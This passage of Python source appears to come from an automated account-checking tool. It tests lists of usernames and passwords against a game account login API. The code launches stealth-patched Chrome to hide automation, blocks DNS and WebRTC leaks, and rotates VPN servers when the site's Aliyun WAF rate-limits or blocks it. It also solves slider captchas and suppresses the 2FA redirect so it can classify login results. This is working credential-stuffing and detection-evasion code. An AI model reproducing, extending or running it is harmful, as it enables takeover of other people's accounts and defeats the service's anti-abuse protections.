                        new_ip = await fetch_public_ip(timeout_s=3.0)
                        if new_ip != 'unknown':
                            self.current_ip = new_ip
                elif self.vpn_wait:
                    if self.ip_check and old_ip != 'unknown':
                        msg_wait = f"Switch VPN! IP: {old_ip}"
                        _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}{msg_wait}{W}")
                        if not _TUI_ACTIVE:
                            p_out(f"\n{c(GOLD)}[*] VPN {trigger}: please switch VPN server (current IP: {old_ip})...{W}")
                        deadline = time.monotonic() + 300.0
                        ip_changed = False
                        while time.monotonic() < deadline:
                            await asyncio.sleep(3.0)
                            cand_ip = await fetch_public_ip(timeout_s=3.0)
                            if cand_ip != 'unknown' and cand_ip != old_ip:
                                self.current_ip = cand_ip
                                ip_changed = True
                                break
                        if not ip_changed:
                            if not _TUI_ACTIVE:
                                p_out(f"{c(RED)}[!] Timeout 300s waiting for VPN IP change (still {old_ip}){W}")
                            self.ovpn_failed = True
                            self.epoch += 1
                            raise RuntimeError("VPN IP did not change within 300s - stopping to prevent real IP leak")
                    elif _IS_TTY and not _TUI_ACTIVE:
                        p_out(f"\n{c(GOLD)}[*] VPN {trigger}: switch VPN server then press Enter...{W}")
                        await asyncio.to_thread(input)
                    else:
                        if not _TUI_ACTIVE:
                            p_out(f"\n{c(GOLD)}[*] VPN {trigger}: cooldown {int(self.waf_cooldown)}s (IP not detected)...{W}")
                        await asyncio.sleep(self.waf_cooldown)
                else:
                    if not _TUI_ACTIVE:
                        p_out(f"\n{c(GOLD)}[*] VPN {trigger}: cooldown {int(self.waf_cooldown)}s to let limit recover...{W}")
                    await asyncio.sleep(self.waf_cooldown)
                    if self.ip_check:
                        new_ip = await fetch_public_ip(timeout_s=3.0)
                        if new_ip != 'unknown':
                            self.current_ip = new_ip

                stats_dict['proxy_label'] = self.label()
                self.consec_waf_rate = 0
                self._recent_outcomes.clear()
                self.last_rotate_checked = stats_dict.get('checked', 0)
                if cmd_ok and ip_changed:
                    self.rotations += 1
                    if not _TUI_ACTIVE:
                        p_out(f"{c(GREEN)}[*] VPN resumed (IP: {self.current_ip}) ✓{W}")
                    else:
                        _LIVE_LOGS.append(f" {c(GREEN)}*{W}  {c(GREEN)}VPN resume ({self.current_ip}){W}")
                else:
                    if not _TUI_ACTIVE:
                        p_out(f"{c(GOLD)}[!] VPN resumed without rotation confirmation (IP: {self.current_ip}){W}")
                    else:
                        _LIVE_LOGS.append(f" {c(GOLD)}!{W}  {c(GOLD)}VPN unconfirmed ({self.current_ip}){W}")
                self.epoch += 1
            finally:
                stats_dict['status'] = 'WAF_WAIT' if self.ovpn_failed else (prev_status if prev_status != 'WAF_WAIT' else 'RUNNING')
                self.rotating = False
                self.gate.set()
                _PERF.resume()
                render_dashboard(force=True)
            return True

def _build_proxy_host_resolver_rules() -> str:
    """Block all local Chromium DNS lookups in proxy mode except localhost & configured proxy hosts (domains and IPs)."""
    excludes = ['127.0.0.1', 'localhost']
    seen = set(excludes)
    cand_urls: list[str] = []
    _pv = (_VPNPOOL_CFG.get('proxy_urls') or {}).values() if isinstance(_VPNPOOL_CFG.get('proxy_urls'), dict) else ()
    for raw_u in (_VPNPOOL_CFG.get('api_url') or '', _load_gw_env().get('UFASPROXY_URL', ''), *_LEASED_PROXIES_MEM, *_pv):
        if raw_u:
            cand_urls.append(raw_u)
    if PROXY_FILE and os.path.isfile(PROXY_FILE):
        cand_urls.extend(load_proxies(PROXY_FILE))
    for ru in cand_urls:
        try:
            parsed_p = parse_proxy(ru)
            u_src = parsed_p['server'] if (parsed_p and parsed_p.get('server')) else (ru if '://' in ru else f'http://{ru}')
            h = (urllib.parse.urlsplit(u_src).hostname or '').strip('[]').strip().lower()
            if not h or h in seen:
                continue
            if re.fullmatch(r'[a-z0-9.:-]{1,253}', h):
                seen.add(h)
                excludes.append(h)
        except Exception:
            continue
    _INIT_RESOLVER_HOSTS.clear()
    _INIT_RESOLVER_HOSTS.update(seen)
    return 'MAP * ~NOTFOUND , ' + ' , '.join(f'EXCLUDE {h}' for h in excludes)


# ── Smart Browser Launcher (Patchright Chrome CDP / Chromium / Termux) ─────

async def launch_browser_smart(headless=True, humanize=True, proxy_server: str = '', disk_cache_dir: str = ''):
    global _LAUNCH_LOCK
    # Independent CDP Chrome processes use isolated ports & profile dirs; don't queue behind sibling boots.
    if proxy_server and _will_use_cdp_chrome():
        return await _launch_browser_smart_locked(headless=headless, humanize=humanize, proxy_server=proxy_server, disk_cache_dir=disk_cache_dir)
    if _LAUNCH_LOCK is None:
        _LAUNCH_LOCK = asyncio.Lock()
    async with _LAUNCH_LOCK:
        return await _launch_browser_smart_locked(headless=headless, humanize=humanize, proxy_server=proxy_server, disk_cache_dir=disk_cache_dir)

async def _launch_browser_smart_locked(headless=True, humanize=True, proxy_server: str = '', disk_cache_dir: str = ''):
    global _driver_pid, _pw_instance, _USING_STEALTH_PATCH, _USING_PATCHRIGHT, _USING_PATCHRIGHT_LINUX
    is_root = (os.name != 'nt' and hasattr(os, 'geteuid') and os.geteuid() == 0)
    _bg_kill_args = [
        '--overscroll-history-navigation=0',
        # Preserve Playwright default disabled features so last-flag-wins doesn't re-enable them
        '--disable-features=' + ','.join((
            'AcceptCHFrame', 'AvoidUnnecessaryBeforeUnloadCheckSync',
            'DestroyProfileOnBrowserClose', 'DialMediaRouteProvider',
            'GlobalMediaControls', 'HttpsUpgrades', 'LensOverlay',
            'MediaRouter', 'PaintHolding', 'ThirdPartyStoragePartitioning',
            'BlockOriginHeaderModificationOnRedirect', 'AvoidCorsURLLoaderRestartOnRedirect',
            'Translate', 'AutoDeElevate', 'OptimizationHints',
            'NetworkTimeServiceQuerying', 'AimEnabled',
            'OverscrollHistoryNavigation',
            'DnsOverHttps', 'AsyncDns', 'SpeculativeServiceWorkerStartOnQueryInput',
            'SpareRendererForSitePerProcess', 'BackForwardCache', 'PreloadMediaEngagementData',
            'MediaEngagementBypassAutoplayPolicies', 'OptimizationTargetPrediction',
            'OptimizationGuideModelDownloading',
        )),
        '--force-webrtc-ip-handling-policy=disable_non_proxied_udp',
        '--enforce-webrtc-ip-permission-check',
        '--disable-quic',
        '--dns-prefetch-disable',
        '--disable-background-networking',
        '--disable-sync',
        '--disable-component-update',
        '--disable-domain-reliability',
        '--disable-breakpad',
        '--disable-extensions',
        '--disable-translate',
        '--disable-backgrounding-occluded-windows',
        '--disable-renderer-backgrounding',
        '--no-first-run',
        '--no-default-browser-check',
        '--mute-audio',
        '--no-pings',
        '--js-flags=--max-old-space-size=384',
    ]
    if (HEADLESS and os.name != 'nt' and not _has_wsl_d3d12_gpu()) or _PLAT['is_termux_native'] or _PLAT['is_proot']:
        _bg_kill_args.extend(['--disable-gpu', '--disable-software-rasterizer'])
    if _PLAT['is_termux_native'] or _PLAT['is_proot']:
        _bg_kill_args.append('--no-zygote')
    if not _PLAT['shm_ok']:
        _bg_kill_args.append('--disable-dev-shm-usage')
    if is_root or _PLAT['is_android'] or _PLAT['is_proot'] or _PLAT['is_termux_native'] or not _PLAT['shm_ok']:
        _bg_kill_args.append('--no-sandbox')
    if PROXY_ENABLED:
        _bg_kill_args.append('--proxy-bypass-list=<-loopback>')
        _bg_kill_args.append(f'--host-resolver-rules={_build_proxy_host_resolver_rules()}')
        for _px_env in ('NO_PROXY', 'no_proxy', 'HTTP_PROXY', 'HTTPS_PROXY', 'ALL_PROXY', 'http_proxy', 'https_proxy', 'all_proxy'):
            os.environ.pop(_px_env, None)
    c_args = [
        '--disable-blink-features=AutomationControlled',
        '--no-sandbox',
        *_bg_kill_args,
    ]
    if _PLAT['is_termux_native'] or _PLAT['is_proot']:
        c_args.extend(['--no-zygote', '--disable-gpu', '--disable-software-rasterizer'])
    elif not _PLAT['is_win'] and _has_wsl_d3d12_gpu():
        c_args.extend(['--ignore-gpu-blocklist', '--use-gl=angle', '--use-angle=gl', '--disable-gpu-vsync'])

    _USING_PATCHRIGHT = False
    _USING_PATCHRIGHT_LINUX = False
    _last_cdp_err = ''
    chrome_bin = _find_google_chrome() if (not _PLAT['is_termux_native'] and _PATCHRIGHT_AVAILABLE and _pr_async_playwright is not None) else None
    if chrome_bin:
        pr_args = [
            '--disable-dev-shm-usage',
            '--no-first-run',
            '--no-default-browser-check',
            '--mute-audio',
            '--disable-quic',
            '--dns-prefetch-disable',
            '--disable-background-networking',
            '--disable-background-timer-throttling',
            '--disable-renderer-backgrounding',
            '--disable-backgrounding-occluded-windows',
            '--disable-component-update',
            '--disable-domain-reliability',
            '--disable-breakpad',
            '--disable-extensions',
            '--disable-sync',
            '--no-pings',
            '--disk-cache-size=33554432',
            '--media-cache-size=1048576',
            '--force-webrtc-ip-handling-policy=disable_non_proxied_udp',
            '--enforce-webrtc-ip-permission-check',
            '--disable-features=' + ','.join((
                'OptimizationHints', 'OptimizationTargetPrediction', 'OptimizationGuideModelDownloading',
                'NetworkTimeServiceQuerying', 'DnsOverHttps', 'AsyncDns', 'MediaRouter',
                'DialMediaRouteProvider', 'HttpsUpgrades', 'BackForwardCache',
                'SpareRendererForSitePerProcess', 'SpeculativeServiceWorkerStartOnQueryInput',
                'Translate', 'AcceptCHFrame', 'LensOverlay',
            )),
            '--js-flags=--max-old-space-size=256',
        ]
        if disk_cache_dir:
            pr_args.append(f'--disk-cache-dir={disk_cache_dir}')
        if is_root or _PLAT['is_proot']:
            pr_args.insert(0, '--no-sandbox')
        if _PLAT['is_proot']:
            pr_args.append('--no-zygote')
        if not _PLAT['is_win']:
            if _has_wsl_d3d12_gpu():
                pr_args.extend(['--ignore-gpu-blocklist', '--use-gl=angle', '--use-angle=gl', '--disable-gpu-vsync'])
            else:
                pr_args.extend(['--disable-gpu', '--window-size=1280,720', '--num-raster-threads=1'])
        if proxy_server:
            pr_args.append(f'--proxy-server={proxy_server}')
            pr_args.append('--proxy-bypass-list=<-loopback>')
            pr_args.append(f'--host-resolver-rules={_build_proxy_host_resolver_rules()}')
        elif PROXY_ENABLED:
            pr_args.append('--proxy-bypass-list=<-loopback>')
            pr_args.append(f'--host-resolver-rules={_build_proxy_host_resolver_rules()}')
        eff_headless = headless
        launch_env = None
        _xvfb_owned = None
        _disp_lbl = 'WinGUI'
        if _PLAT['is_win']:
            # Use native Windows ANGLE/GPU (SwiftShader forces CPU rasterization and stalls multi-browser drags to ~8s).
            if headless:
                pr_args.append('--window-size=1280,720')
            eff_headless = False
        else:
            disp = _ensure_xvfb_display(force_new=False)
            _xvfb_owned = _LAST_XVFB
            if disp:
                eff_headless = False
                _disp_lbl = 'Xvfb'
                launch_env = {**os.environ, 'DISPLAY': disp}
            elif eff_headless:
                pr_args.append('--headless=new')
                eff_headless = False
                _disp_lbl = 'HeadlessNew'
        if not eff_headless:
            for _cdp_try in range(2):
                pw_pr = None
                pr_pid = None
                cdp_proc = None
                cdp_dir = None
                if _cdp_try > 0 and not _PLAT['is_win'] and _disp_lbl == 'Xvfb' and _xvfb_owned is None:
                    disp = _ensure_xvfb_display(force_new=True)
                    _xvfb_owned = _LAST_XVFB
                    if disp:
                        launch_env = {**os.environ, 'DISPLAY': disp}
                try:
                    # Launch clean Chrome without Playwright's ~25 automation flags; attach via connect_over_cdp.
                    cdp_port = _alloc_free_port()
                    cdp_dir = tempfile.mkdtemp(prefix='obv_cdp_')
                    cmd_pr = [chrome_bin, f'--remote-debugging-port={cdp_port}', f'--user-data-dir={cdp_dir}', *pr_args]
                    _popen_kw = {'stdin': subprocess.DEVNULL, 'stdout': subprocess.DEVNULL, 'stderr': subprocess.DEVNULL, 'env': launch_env}
                    if os.name == 'nt':
                        _popen_kw['creationflags'] = getattr(subprocess, 'CREATE_NEW_PROCESS_GROUP', 0x00000200)
                    cdp_proc = subprocess.Popen(cmd_pr, **_popen_kw)
                    pr_pid = cdp_proc.pid
                    if pr_pid:
                        _driver_pid = pr_pid
                        _driver_pids.add(pr_pid)
                        _CDP_PROCS[pr_pid] = (cdp_proc, cdp_dir)
                        if _disp_lbl == 'Xvfb' and disp:
                            _CDP_XVFB_DISPS[pr_pid] = disp
                        if _xvfb_owned:
                            _CDP_XVFBS[pr_pid] = _xvfb_owned
                            _xvfb_owned = None
                    opener_no_proxy = urllib.request.build_opener(urllib.request.ProxyHandler({}))
                    cdp_url = f"http://127.0.0.1:{cdp_port}"
                    cdp_ready = False
                    dl_cdp = time.monotonic() + 15.0
                    while time.monotonic() < dl_cdp:
                        if cdp_proc.poll() is not None:
                            raise RuntimeError(f"Chrome exited early ({cdp_proc.returncode})")
                        try:
                            def _probe_cdp():
                                with opener_no_proxy.open(f"{cdp_url}/json/version", timeout=0.4) as r:
                                    return r.status == 200
                            if await _run_daemon_blocking(_probe_cdp, timeout_s=1.0):
                                cdp_ready = True
                                break
                        except Exception:
                            pass
                        await asyncio.sleep(0.03)
                    if not cdp_ready:
                        raise RuntimeError("Chrome CDP endpoint timeout")
                    pw_pr = await _pr_async_playwright().start()
                    _pw_instance = pw_pr
                    if pw_pr not in _pw_instances:
                        _pw_instances.append(pw_pr)
                    b = await asyncio.wait_for(
                        pw_pr.chromium.connect_over_cdp(cdp_url),
                        timeout=15.0,
                    )
                    _USING_STEALTH_PATCH = True
                    _USING_PATCHRIGHT = True
                    # Keep native Chrome platform/UA/WebGL unspoofed (Win32 spoof triggers Aliyun F001).
                    _USING_PATCHRIGHT_LINUX = False
                    _BROWSER_META[b] = (pr_pid, pw_pr)
                    if not _TUI_ACTIVE:
                        p_out(f"{c(GREEN)}[*] Patchright Chrome CDP ({_disp_lbl}) [{_PLAT['tag']}] ready ✓{W}")
                    return b
                except BaseException as pr_err:
                    if pw_pr is not None:
                        with contextlib.suppress(BaseException):
                            await asyncio.wait_for(asyncio.shield(pw_pr.stop()), timeout=1.0)
                        if pw_pr in _pw_instances:
                            _pw_instances.remove(pw_pr)
                    if pr_pid:
                        _cleanup_cdp_proc(pr_pid)
                        _kill_pid_tree(pr_pid)
                        _driver_pids.discard(pr_pid)
                    elif cdp_dir:
                        shutil.rmtree(cdp_dir, ignore_errors=True)
                    if _xvfb_owned and (_xvfb_owned[1] not in _CDP_XVFB_DISPS.values()):
                        _stop_xvfb_entry(_xvfb_owned)
                    _xvfb_owned = None
                    if _driver_pid == pr_pid:
                        _driver_pid = None
                    _pw_instance = None
                    if isinstance(pr_err, (asyncio.CancelledError, KeyboardInterrupt, SystemExit)):
                        raise
                    if _cdp_try == 0 and (
                        isinstance(pr_err, (TimeoutError, asyncio.TimeoutError))
                        or 'timeout' in str(pr_err).lower()
                        or (not _PLAT['is_win'] and _disp_lbl == 'Xvfb' and _xvfb_owned is None and 'exited early' in str(pr_err).lower())
                    ):
                        dbg(f"Patchright Chrome CDP timeout ({pr_err}) → retrying once")
                        continue
                    _last_cdp_err = str(pr_err)[:120]
                    dbg(f"Patchright Chrome launch failed ({pr_err}) → falling back")
                    break

    using_pr_fallback = False
    if not _PLAT['is_termux_native'] and _pr_async_playwright is not None:
        async_playwright = _pr_async_playwright
        using_pr_fallback = True
    else:
        if _PLAT['is_termux_native']:
            dbg("Termux-Native (Bionic) detected → using system Chromium + Playwright")
        from playwright.async_api import async_playwright
    sys_bin = _find_system_chromium()
    if _PLAT['is_termux_native'] and not sys_bin:
        raise RuntimeError("Termux-Native requires chromium: run 'pkg update && pkg install chromium' (or use proot-distro ubuntu)")
    if PROXY_ENABLED and not _PLAT['is_termux_native'] and (not sys_bin or not using_pr_fallback):
        raise RuntimeError(
            f"Proxy mode requires system Chrome/Brave/Edge via Patchright; refusing unstealthed Chromium fallback "
            f"(patchright={using_pr_fallback}, sys_bin={bool(sys_bin)}, cdp_err={_last_cdp_err!r})"
        )
    pw = await async_playwright().start()
    _pw_instance = pw
    _local_pw_pid = None
    try:
        _local_pw_pid = pw._impl_obj._connection._transport._proc.pid
        _driver_pid = _local_pw_pid
    except Exception:
        pass
    fb_headless = headless
    fb_args = list(c_args)
    if _PLAT['is_win']:
        if headless:
            fb_args.append('--window-size=1280,720')
        fb_headless = False
    try:
        b = None
        if sys_bin:
            b = await pw.chromium.launch(executable_path=sys_bin, headless=fb_headless, args=fb_args)
        else:
            try:
                b = await pw.chromium.launch(channel='chrome', headless=fb_headless, args=fb_args)
            except Exception:
                b = await pw.chromium.launch(headless=fb_headless, args=fb_args)
        _USING_STEALTH_PATCH = True
        if using_pr_fallback:
            _USING_PATCHRIGHT = True
        if not _TUI_ACTIVE:
            lbl = os.path.basename(sys_bin) if sys_bin else ("Patchright Chromium" if using_pr_fallback else "Playwright Chromium")
            p_out(f"{c(GOLD)}[*] {lbl} [{_PLAT['tag']}] active (VPN stealth patch){W}")
        _pw_instances.append(pw)
        try:
            _bp = b._impl_obj._connection._transport._proc.pid
            _driver_pid = _bp
            if _bp:
                _driver_pids.add(_bp)
            _BROWSER_META[b] = (_bp, pw)
            _LAUNCHED_BROWSERS.add(b)
        except Exception:
            pass
        return b
    except BaseException:
        try:
            await asyncio.wait_for(pw.stop(), timeout=3.0)
        except BaseException:
            if _local_pw_pid:
                _kill_pid_tree(_local_pw_pid)
        if _driver_pid == _local_pw_pid:
            _driver_pid = None
        _pw_instance = None
        raise

# ── Core Browser Login via Manual Form Typing ────────────────────────────────
async def _wait_req_or_resp(req_sent: asyncio.Event, resp_event: asyncio.Event, timeout_s: float = 2.0) -> bool:
    """Wait until either the browser dispatches the post-captcha POST or a response arrives (prevents double-submit race)."""
    if req_sent.is_set() or resp_event.is_set():
        return True
    w_req = asyncio.create_task(req_sent.wait())
    w_rsp = asyncio.create_task(resp_event.wait())
    try:
        done, _ = await asyncio.wait({w_req, w_rsp}, timeout=timeout_s, return_when=asyncio.FIRST_COMPLETED)
        return bool(done)
    finally:
        for wt in (w_req, w_rsp):
            if not wt.done():
                wt.cancel()
        with contextlib.suppress(BaseException):
            await asyncio.gather(w_req, w_rsp, return_exceptions=True)


_WAF_SLIDER_MARKERS = ('nocaptcha', 'awsc', 'waf_nc_block', 'sliding')
_WAF_HARD_BLOCK_MARKERS = (
    'you have been blocked',
    'has been blocked',
    'block_message',
    'renderdata',
    '405 not allowed',
    'potential threats to the server',
)
_WAF_BLOCK_DOM_JS = """() => {
    if (document.querySelector('input[type=password]')) return false;
    const sl = document.querySelector('#aliyunCaptcha-sliding-slider, .btn_slide, #waf_nc_block, #WAF_NC_WRAPPER');
    if (sl && sl.getBoundingClientRect().width > 0 && getComputedStyle(sl).display !== 'none' && getComputedStyle(sl).visibility !== 'hidden') return false;
    if (document.querySelector('#block_message, #renderData, #en_block')) return true;
    const txt = (document.body ? document.body.innerText : '').toLowerCase();
    return txt.includes('you have been blocked') || txt.includes('has been blocked') || txt.includes('405 not allowed') || txt.includes('potential threats to the server');
}"""


def _is_hard_waf_block_html(body_low: str) -> bool:
    """Return True iff HTML indicates a hard Aliyun/nginx IP block (no solvable slider challenge)."""
    if not body_low:
        return False
    if any(k in body_low for k in _WAF_SLIDER_MARKERS):
        return False
    return any(k in body_low for k in _WAF_HARD_BLOCK_MARKERS)


async def _page_has_block_dom(page) -> bool:
    """Return True iff page DOM displays an Aliyun 405/403 block page without password/slider."""
    try:
        return bool(await page.evaluate(_WAF_BLOCK_DOM_JS))
    except Exception:
        return False


async def do_login_via_browser(page, ctx, user: str, passw: str, wid: int = 0, waf_lock: asyncio.Lock | None = None,
                               drag_lock: asyncio.Lock | None = None, bring_front: bool = False,
                               fill_lock: asyncio.Lock | None = None) -> tuple[str, dict]:
    """Submit form and capture login response using Direct Vue Bridge + Fallback Natural Typing."""
    api_result = {"json": None, "raw": None, "had_waf": False, "waf_html": False, "waf_blocked": False, "proxy_err": False, "proxy_407": False, "proxy_err_detail": ""}
    resp_event = asyncio.Event()
    req_sent = asyncio.Event()

    def _proxy_err_res() -> tuple[str, dict]:
        d = {'message': 'PROXY_HTTP_ERR'}
        if api_result.get("proxy_err_detail"):
            d['detail'] = api_result["proxy_err_detail"]
        return 'ERR', d

    expected_md5 = hashlib.md5(passw.encode('utf-8')).hexdigest()

    def on_req(req):
        if req.method == 'POST' and ('mpass' in req.url or 'accountmtapi' in req.url):
            try:
                post_raw = req.post_data or ''
                if post_raw:
                    pd = json.loads(post_raw)
                    if not isinstance(pd, dict):
                        return
                    sent_op = pd.get('op', '')
                    if sent_op and sent_op != 'new_login_pwd':
                        return
                    p_obj = pd.get('params') if isinstance(pd.get('params'), dict) else {}
                    sent_acct = p_obj.get('account') or pd.get('account') or pd.get('email') or ''
                    if sent_acct and str(sent_acct).strip().lower() != user.strip().lower():
                        return
                    sent_md5 = p_obj.get('md5pwd') or pd.get('md5pwd') or ''
                    if sent_md5 and str(sent_md5).lower() != expected_md5:
                        return
                if not TRACK_BYTES and _METER_PROXY is None:
                    stats['bytes_used'] += len(post_raw.encode('utf-8', 'ignore')) + 420
                req_sent.set()
            except Exception:
                req_sent.set()

    async def on_resp(resp):
        if 'mpass' in resp.url or 'accountmtapi' in resp.url:
            try:
                if resp.request.method != 'POST':
                    return
                post_raw = resp.request.post_data or ''
                if post_raw:
                    try:
                        pd = json.loads(post_raw)
                        if isinstance(pd, dict):
                            sent_op = pd.get('op', '')
                            if sent_op and sent_op != 'new_login_pwd':
                                return
                            p_obj = pd.get('params') if isinstance(pd.get('params'), dict) else {}
                            sent_acct = p_obj.get('account') or pd.get('account') or pd.get('email') or ''
                            if sent_acct and str(sent_acct).strip().lower() != user.strip().lower():
                                return
                            sent_md5 = p_obj.get('md5pwd') or pd.get('md5pwd') or ''
                            if sent_md5 and str(sent_md5).lower() != expected_md5:
                                return
                    except Exception:
                        pass
                # Check HTTP status BEFORE resp.text() so empty/aborted 405/407 never hang 12s
                if resp.status == 407:
                    api_result["proxy_err"] = True
                    api_result["proxy_407"] = True
                    api_result["proxy_err_detail"] = "HTTP_407"
                    resp_event.set()
                    return
                if resp.status in (403, 405):
                    body_low = ''
                    body_len = 0
                    try:
                        body_txt = await asyncio.wait_for(resp.text(), timeout=1.5)
                        body_len = len(body_txt.encode('utf-8', 'ignore'))
                        body_low = body_txt.lower()
                    except Exception:
                        pass
                    if not TRACK_BYTES and _METER_PROXY is None:
                        stats['bytes_used'] += (body_len + 450) if body_len else 520
                    _has_sl_m = any(k in body_low for k in _WAF_SLIDER_MARKERS)
                    if _is_hard_waf_block_html(body_low):
                        api_result["waf_blocked"] = True
                        api_result["had_waf"] = True
                        resp_event.set()
                        return
                    if resp.status == 405 or _has_sl_m:
                        if _has_sl_m:
                            api_result["waf_html"] = True
                        api_result["had_waf"] = True
                        resp_event.set()
                        return
                    api_result["proxy_err"] = True
                    api_result["proxy_err_detail"] = f"HTTP_{resp.status}"
                    resp_event.set()
                    return
                if resp.status == 429 or resp.status >= 500:
                    body_low = ''
                    body_len = 0
                    try:
                        body_txt = await asyncio.wait_for(resp.text(), timeout=2.0)
                        body_len = len(body_txt.encode('utf-8', 'ignore'))
                        body_low = body_txt.lower()
                    except Exception:
                        pass
                    if not TRACK_BYTES and _METER_PROXY is None:
                        stats['bytes_used'] += (body_len + 450) if body_len else 520
                    if any(k in body_low for k in ('aliyun', 'waf', 'captcha', '<html')):
                        api_result["had_waf"] = True
                        api_result["waf_html"] = True
                    else:
                        api_result["proxy_err"] = True
                        api_result["proxy_err_detail"] = f"HTTP_{resp.status}"
                    resp_event.set()
                    return
                body = await asyncio.wait_for(resp.text(), timeout=5.0)
                if not TRACK_BYTES and _METER_PROXY is None:
                    stats['bytes_used'] += len(body.encode('utf-8', 'ignore')) + 450
                body_stripped = body.strip().lstrip('\ufeff').strip()
                body_low = body_stripped.lower()
                if not body_stripped.startswith('{'):
                    if any(k in body_low for k in ('aliyun', 'waf', 'captcha', '<html')):
                        api_result["had_waf"] = True
                        api_result["waf_html"] = True
                        resp_event.set()
                    elif resp.status >= 400:
                        api_result["proxy_err"] = True
                        api_result["proxy_err_detail"] = f"HTTP_{resp.status}"
                        resp_event.set()
                else:
                    j = json.loads(body_stripped)
                    if isinstance(j, dict) and j.get('code') is not None:
                        api_result["json"] = j
                        resp_event.set()
                    elif resp.status >= 400:
                        api_result["proxy_err"] = True
                        api_result["proxy_err_detail"] = f"HTTP_{resp.status}"
                        resp_event.set()
            except Exception:
                pass

    def on_req_fail(req):
        if req.method == 'POST' and ('mpass' in req.url or 'accountmtapi' in req.url):
            fail_txt = str(getattr(req, 'failure', '') or '')
            if 'ERR_ABORTED' in fail_txt and not req_sent.is_set():
                return
            post_raw = getattr(req, 'post_data', None) or ''
            if post_raw:
                try:
                    pd = json.loads(post_raw)
                    if isinstance(pd, dict):
                        sent_op = pd.get('op', '')
                        if sent_op and sent_op != 'new_login_pwd':
                            return
                        p_obj = pd.get('params') if isinstance(pd.get('params'), dict) else {}
                        sent_acct = p_obj.get('account') or pd.get('account') or pd.get('email') or ''
                        if sent_acct and str(sent_acct).strip().lower() != user.strip().lower():
                            return
                        sent_md5 = p_obj.get('md5pwd') or pd.get('md5pwd') or ''
                        if sent_md5 and str(sent_md5).lower() != expected_md5:
                            return
                except Exception:
                    pass
            api_result["proxy_err"] = True
            api_result["proxy_err_detail"] = f"NET_{fail_txt[:30]}"
            req_sent.set()
            resp_event.set()

    page.on("request", on_req)
    page.on("response", on_resp)
    page.on("requestfailed", on_req_fail)
    try:
        # 1. Trigger Vue XHR directly without wait_for_selector IPC roundtrip (fallback wait if DOM missing)
        dbg(f"w{wid:02d} check {user}")
        _vue_js = """([u, p]) => {
            let el = document.querySelector('.content-but');
            let formComp = null;
            while (el) {
                if (el.__vue__ && el.__vue__.submit) { formComp = el.__vue__; break; }
                el = el.parentElement;
            }
            if (!formComp) return false;
            // ponytail: prevent Vue from redirecting to the OTP page on 2FA (1086)
            formComp.jump = function() {};
            if (formComp.$router) formComp.$router.push = function() {};
            formComp.submitState = false;
            formComp.submitforbiden = false;
            formComp.emailerror = false;
            formComp.passworderror = false;
            formComp.email = u;
            formComp.password = p;
            if (formComp.setemailvalue) formComp.setemailvalue(u);
            if (formComp.setpasswordvalue) formComp.setpasswordvalue(p);
            const inpE = document.querySelector('input[type="text"]');
            const inpP = document.querySelector('input[type="password"]');
            if (inpE && inpE.value !== u) { inpE.value = u; inpE.dispatchEvent(new Event('input', {bubbles:true})); }
            if (inpP && inpP.value !== p) { inpP.value = p; inpP.dispatchEvent(new Event('input', {bubbles:true})); }
            formComp.submit();
            if (formComp.emailerror || formComp.passworderror) return 'CLIENT_INVALID';
            return 'OK';
        }"""
        _client_err_js = """([u, p]) => {
            let el = document.querySelector('.content-but');
            while (el) {
                if (el.__vue__ && el.__vue__.submit) {
                    if (el.__vue__.emailerror || el.__vue__.passworderror) return true;
                    break;
                }
                el = el.parentElement;
            }
            const ei = document.querySelector('input[type="text"], input[type="email"]');
            const pi = document.querySelector('input[type="password"]');
            if (ei && pi && u != null && p != null && (ei.value !== u || pi.value !== p)) return false;
            const errEls = document.querySelectorAll('.input.error, input.error, .error-tip, .el-form-item__error, .el-message--error');
            for (const errEl of errEls) {
                const cs = getComputedStyle(errEl);
                if (errEl.getBoundingClientRect().width > 0 && cs.display !== 'none' && cs.visibility !== 'hidden') {
                    // mtacc marks invalid inputs with .input.error directly without populating textContent
                    if (errEl.classList.contains('error') && (errEl.tagName === 'INPUT' || errEl.classList.contains('input'))) {
                        return true;
                    }
                    if ((errEl.textContent || '').trim().length > 0) return true;
                }
            }
            return false;
        }"""
        _form_vals_js = """() => {
            const ei = document.querySelector('input[type="text"], input[type="email"]') || document.querySelectorAll('input')[0];
            const pi = document.querySelector('input[type="password"]') || document.querySelectorAll('input')[1];
            return [ei ? ei.value : null, pi ? pi.value : null];
        }"""
        async def _inputs_match() -> bool:
            try:
                if hasattr(email_input, 'input_value') and hasattr(pwd_input, 'input_value'):
                    ev, pv = await asyncio.gather(email_input.input_value(), pwd_input.input_value())
                    return ev == user and pv == passw
                vals = await page.evaluate(_form_vals_js)
                if isinstance(vals, (list, tuple)) and len(vals) >= 2 and (vals[0] is not None or vals[1] is not None):
                    return vals[0] == user and vals[1] == passw
            except Exception:
                return False
            return True
        if _USING_PATCHRIGHT:
            vue_submitted = False
        else:
            vue_res = await asyncio.wait_for(page.evaluate(_vue_js, [user, passw]), timeout=6.0)
            if vue_res == 'CLIENT_INVALID':
                return 'INVALID', {'message': 'Client_InvalidLengthOrFormat'}
            vue_submitted = (vue_res == 'OK')
        if not vue_submitted:
            try:
                await page.wait_for_selector('input[type="password"]', timeout=3500)
            except Exception:
                _eff_drag_lock = drag_lock or waf_lock
                with contextlib.suppress(Exception):
                    page._waf_f011 = False
                    page._waf_f001 = False
                    page._waf_f010 = False
                ok_w = await solve_waf(page, ctx, drag_lock=_eff_drag_lock, bring_front=bring_front)
                if not ok_w and getattr(page, '_waf_f011', False):
                    return 'WAF', {'message': 'waf_f011', 'waf_f011': True}
                if not ok_w and getattr(page, '_waf_f010', False):
                    return 'WAF', {'message': 'waf_f010', 'waf_f010': True}
                if not ok_w and getattr(page, '_waf_f001', False):
                    return 'WAF', {'message': 'waf_slider_f001', 'waf_f001': True}
                if not ok_w or LOGIN_PAGE.split('?', 1)[0] not in (page.url or ''):
                    await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=12000)
                try:
                    await page.wait_for_selector('input[type="password"], #block_message, #renderData', timeout=5000)
                except Exception:
                    pass
                if await _page_has_block_dom(page):
                    return 'WAF', {'message': 'waf_ip_blocked'}
                _has_pwd_rl = False
                try:
                    _has_pwd_rl = bool(await page.evaluate('() => !!document.querySelector("input[type=\'password\']")'))
                except Exception:
                    pass
                if not _has_pwd_rl:
                    try:
                        _st_rl = await page.evaluate(_SLIDER_STATE_JS)
                        if _st_rl and _st_rl.get('vis'):
                            return 'WAF', {'message': 'waf_challenge_on_reload'}
                    except Exception:
                        pass
                    return 'ERR', {'message': 'login_form_not_loaded'}
